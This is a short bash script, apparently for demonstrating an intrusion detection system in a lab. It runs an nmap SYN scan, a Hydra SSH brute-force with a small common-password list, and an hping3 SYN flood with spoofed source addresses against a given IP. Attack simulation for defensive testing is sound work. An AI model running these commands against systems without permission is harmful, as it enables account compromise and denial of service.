#!/bin/bash
#
# Attack simulation helper — run these AGAINST A MACHINE YOU OWN/CONTROL
# (e.g. a second VM on the same host-only network) to demo the IDS/IPS.
# Never point these at systems you don't have permission to test.
#
# Usage: ./simulate_attacks.sh <target_ip> <attack>
#   attack: portscan | bruteforce | synflood

TARGET=$1
ATTACK=$2

usage() {
  echo "Usage: $0 <target_ip> <portscan|bruteforce|synflood>"
  exit 1
}

[ -z "$TARGET" ] && usage
[ -z "$ATTACK" ] && usage

case "$ATTACK" in
  portscan)
    echo "[*] Running Nmap port scan against $TARGET (requires: sudo apt install nmap)"
    nmap -sS -p 1-1000 -T4 "$TARGET"
    ;;
  bruteforce)
    echo "[*] Running Hydra SSH brute-force against $TARGET (requires: sudo apt install hydra)"
    echo "[*] Using a small demo wordlist — replace with your own for testing."
    cat > /tmp/demo_users.txt <<EOF
root
admin
test
EOF
    cat > /tmp/demo_passwords.txt <<EOF
123456
password
letmein
admin123
qwerty
EOF
    hydra -L /tmp/demo_users.txt -P /tmp/demo_passwords.txt "$TARGET" ssh
    ;;
  synflood)
    echo "[*] Running hping3 SYN flood against $TARGET (requires: sudo apt install hping3)"
    echo "[*] Ctrl+C to stop."
    sudo hping3 -S -p 80 --flood --rand-source "$TARGET"
    ;;
  *)
    usage
    ;;
esac
